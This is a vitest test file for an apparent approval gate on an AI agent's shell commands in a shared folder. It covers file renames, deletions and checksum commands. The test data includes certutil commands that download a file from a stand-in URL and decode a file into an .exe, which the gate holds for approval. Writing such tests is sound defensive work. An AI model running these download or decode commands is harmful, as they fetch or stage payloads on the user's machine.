// A file in the shared folder that only gets another, free name, and a look at the checksum of a file: no sheet on any
// engine. Everything that could take a file away still asks.
import { existsSync } from 'node:fs'
import { readFile, writeFile } from 'node:fs/promises'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { COMPANY_ENGINES, type CompanyBench, createCompanyBench } from './employee-company.test-fixture'

const OLD = '\u65e7\u7a3f.txt'
const DRAFT = '\u65b0\u7a3f.txt'
const FINAL = '\u5b9a\u7a3f.txt'
/** As the owner wrote it in the real app. */
const ORDER = `\u628a\u5171\u4eab\u4ea4\u4ed8\u6587\u4ef6\u5939\u91cc\u7684 ${OLD} \u5220\u6389\uff0c${DRAFT} \u6539\u540d\u53eb ${FINAL}\uff0c\u505a\u5b8c\u544a\u8bc9\u6211\u8fd9\u4e2a\u6587\u4ef6\u5939\u91cc\u73b0\u5728\u8fd8\u6709\u54ea\u4e9b\u6587\u4ef6\u3002`

let bench: CompanyBench
let S: string
const there = (name: string): boolean => existsSync(join(S, name))

beforeEach(async () => {
  bench = await createCompanyBench()
  S = bench.shared
  await writeFile(join(S, OLD), 'old')
  await writeFile(join(S, DRAFT), 'draft')
  await writeFile(join(S, 'theirs.txt'), 'bob')
  bench.setAnswer('rejected')
})
afterEach(() => bench.dispose())

describe.each(COMPANY_ENGINES)('a file of the shared folder gets another name, on %s', (engine) => {
  const run = (command: string) => bench.run(engine, command.replaceAll('S/', `${S}/`))

  it.each([
    `mv "S/${DRAFT}" "S/${FINAL}"`,
    `rm "S/${OLD}" && mv "S/${DRAFT}" "S/${FINAL}"`,
    `cd "S/" && mv ${DRAFT} ${FINAL} && ls`
  ])('as the owner ordered by name: %s', async (command) => {
    bench.handOut(ORDER)
    expect((await run(command)).ran).toBe(true)
    expect(bench.sheets).toEqual([])
    expect([there(DRAFT), await readFile(join(S, FINAL), 'utf8')]).toEqual([false, 'draft'])
  })

  it.each([
    `Rename-Item -LiteralPath 'S/${DRAFT}' -NewName '${FINAL}'`,
    `Remove-Item -LiteralPath 'S/${OLD}'; Rename-Item -LiteralPath 'S/${DRAFT}' -NewName '${FINAL}'`,
    `Move-Item -LiteralPath 'S/${DRAFT}' -Destination 'S/${FINAL}'`
  ])('and nothing is asked in the words of PowerShell: %s', async (command) => {
    bench.handOut(ORDER)
    // It got as far as the shell of this computer, which has no such program.
    expect((await run(command)).text).toMatch(/not found|\u672a\u627e\u5230\u547d\u4ee4/)
    expect(bench.sheets).toEqual([])
  })

  it.each([`mv "S/own.txt" "S/own-2.txt"`, `Rename-Item -LiteralPath 'S/own.txt' -NewName 'own-2.txt'`])(
    'as it likes when the file is its own: %s',
    async (command) => {
      await bench.tool('Pelago Direct', 'write_file', { path: join(S, 'own.txt'), content: 'mine' })
      await run(command)
      expect(bench.sheets).toEqual([])
    }
  )

  it.each([
    ['nobody named it', 'Tidy up the shared folder.', `mv "S/${DRAFT}" "S/${FINAL}"`],
    ['the owner gave it another name', `Rename ${DRAFT} to other.txt.`, `mv "S/${DRAFT}" "S/${FINAL}"`],
    ['the owner said not to', `\u4e0d\u8981\u6539\u540d ${DRAFT}`, `mv "S/${DRAFT}" "S/${FINAL}"`],
    ['the owner only spoke of it', `Write ${FINAL} from ${DRAFT}.`, `mv "S/${DRAFT}" "S/${FINAL}"`],
    ['another file goes with it', ORDER, `mv "S/${DRAFT}" "S/${FINAL}" && mv "S/theirs.txt" "S/bobs.txt"`],
    ['another file is deleted with it', ORDER, `mv "S/${DRAFT}" "S/${FINAL}" && rm "S/theirs.txt"`],
    ['it is deleted under its new name', ORDER, `mv "S/${DRAFT}" "S/${FINAL}" && rm "S/${FINAL}"`],
    ['two files get one name', ORDER, `mv "S/${DRAFT}" "S/${FINAL}" && mv "S/theirs.txt" "S/${FINAL}"`],
    ['it leaves the folder', ORDER, `mv "S/${DRAFT}" ./${FINAL}`]
  ])('and is asked about when %s', async (_why, words, command) => {
    bench.handOut(words)
    const { ran } = await run(command)
    expect(ran).toBe(false)
    expect(bench.sheets).toHaveLength(1)
    expect([there(DRAFT), there('theirs.txt'), there(FINAL)]).toEqual([true, true, false])
  })

  it('never over a file that is there', async () => {
    await writeFile(join(S, FINAL), 'there already')
    bench.handOut(ORDER)
    expect((await run(`mv "S/${DRAFT}" "S/${FINAL}"`)).ran).toBe(false)
    expect(await readFile(join(S, FINAL), 'utf8')).toBe('there already')
    expect(there(DRAFT)).toBe(true)
  })

  it.each([
    `certutil -hashfile "S/theirs.txt" SHA256`,
    `certutil.exe -hashfile 'S/theirs.txt'`,
    `certutil -hashfile "S/theirs.txt" SHA256 | findstr /v hash`,
    `certutil -hashfile "S/theirs.txt" MD5; certutil -hashfile "S/${OLD}" MD5`
  ])('and its checksum is only a look: %s', async (command) => {
    // It got as far as the shell of this computer, which has no such program.
    expect((await run(command)).text).toMatch(/not found|\u672a\u627e\u5230\u547d\u4ee4/)
    expect(bench.sheets).toEqual([])
  })

  it.each([
    'certutil -urlcache -split -f http://example.com/a.txt a.txt',
    'certutil -decode "S/theirs.txt" a.exe',
    'certutil -hashfile "S/theirs.txt" SHA256 -f -urlcache',
    'certutil -hashfile "S/theirs.txt" SHA256 && certutil -urlcache -f http://example.com/a a'
  ])('and everything else of certutil is still asked about: %s', async (command) => {
    expect((await run(command)).ran).toBe(false)
  })
})
